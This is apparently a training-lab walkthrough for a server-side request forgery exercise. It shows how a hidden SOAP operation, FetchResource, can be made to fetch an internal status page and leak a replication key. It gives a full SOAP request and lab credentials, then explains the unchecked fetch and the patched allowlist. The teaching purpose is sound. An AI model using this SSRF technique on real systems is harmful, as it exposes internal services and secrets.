# SOAP-01 · The operation in the WSDL

## Goal

Read the storage replication key from storage's internal status endpoint
(`http://storage.nexalink.internal:9001/_internal/status`).

## Steps

1. Sign in at http://127.0.0.1:9080 as `maya.chen` (password `NexaLink!2026`) and create an API key on
   **Settings → API keys**. **Developers** lists the SOAP services. Their documentation describes ResourceService
   with one operation, `ListResources`.
2. Read the service description itself: http://127.0.0.1:9080/soap/ResourceService?wsdl. It has a second
   operation, `FetchResource`, with one `Url` element. It returns `Status`, `ContentType`, `Length` and `Content`.
3. Call it with a partner file first. Authenticate with a WS-Security UsernameToken (your user name and the API key
   as a PasswordText), and send no session cookie:

   ```xml
   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
     <soap:Header><wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
       <wsse:UsernameToken><wsse:Username>maya.chen</wsse:Username><wsse:Password>KEY</wsse:Password></wsse:UsernameToken>
     </wsse:Security></soap:Header>
     <soap:Body><r:FetchResource xmlns:r="urn:nexalink:resources">
       <r:Url>http://files.partnerdrive.example/files/contacts.csv</r:Url>
     </r:FetchResource></soap:Body>
   </soap:Envelope>
   ```

   Post it to `/soap/ResourceService` with `Content-Type: text/xml` and `SOAPAction: "urn:nexalink:resources#FetchResource"`.
   `Content` holds the CSV.
4. Change the `Url` to storage's internal status page:

   ```
   http://storage.nexalink.internal:9001/_internal/status
   ```

   `Content` is the status JSON, including `replication_key`.
5. The academy marks the lab solved when the replication key appears in what FetchResource returned.

## Why it works

`FetchResource` was meant for the resource list's own sources. It is not in the documentation, but the WSDL lists
it, and it passes any URL to `urllib.request` with no destination check. Port 9001 on storage answers only inside
the corporate network, where the imports service is.

## In the patched build

`FetchResource` fetches through `safe_fetch`: only partner addresses on ports 80, 443 and 8080. The internal name is
refused before any connection, the call returns a Client fault "We couldn't fetch that URL.", and the academy
records the attempt as *blocked*.
